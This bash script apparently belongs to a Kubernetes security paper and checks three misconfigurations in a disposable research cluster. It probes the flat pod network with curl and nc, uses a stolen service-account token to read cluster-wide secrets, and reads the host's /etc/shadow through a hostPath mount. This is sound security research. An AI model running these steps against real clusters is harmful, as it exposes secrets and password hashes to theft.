#!/bin/bash
# Validate exploitability of the three misconfigurations (paper §3.5).
# Run against the disposable kind research cluster only.
set -uo pipefail

echo "== M1: flat pod network (no NetworkPolicies) — §3.5.1 =="
kubectl exec -n attacker deploy/attacker -- sh -c '
  curl -s -o /dev/null -w "  frontend web-app  HTTP %{http_code}\n" web-app.frontend.svc.cluster.local
  curl -s -o /dev/null -w "  backend  api-server HTTP %{http_code}\n" api-server.backend.svc.cluster.local:8080
  nc -z -w1 postgres.database.svc.cluster.local 5432 && echo "  database postgres:5432 reachable"
'

echo "== M2: excessive RBAC (cluster-admin bound to overprivileged-sa) — §3.5.2 =="
kubectl exec -n attacker deploy/attacker-privileged -- sh -c '
  TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
  CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
  curl -s --cacert "$CA" -H "Authorization: Bearer $TOKEN" \
    https://kubernetes.default.svc/api/v1/secrets \
    -o /dev/null -w "  API /api/v1/secrets  HTTP %{http_code}  (200 == cluster-wide secret read)\n"
'

echo "== M3: privileged container + hostPath (read host /etc/shadow) — §3.5.3 =="
kubectl exec -n attacker deploy/attacker-privileged -- head -n 3 /host/etc/shadow
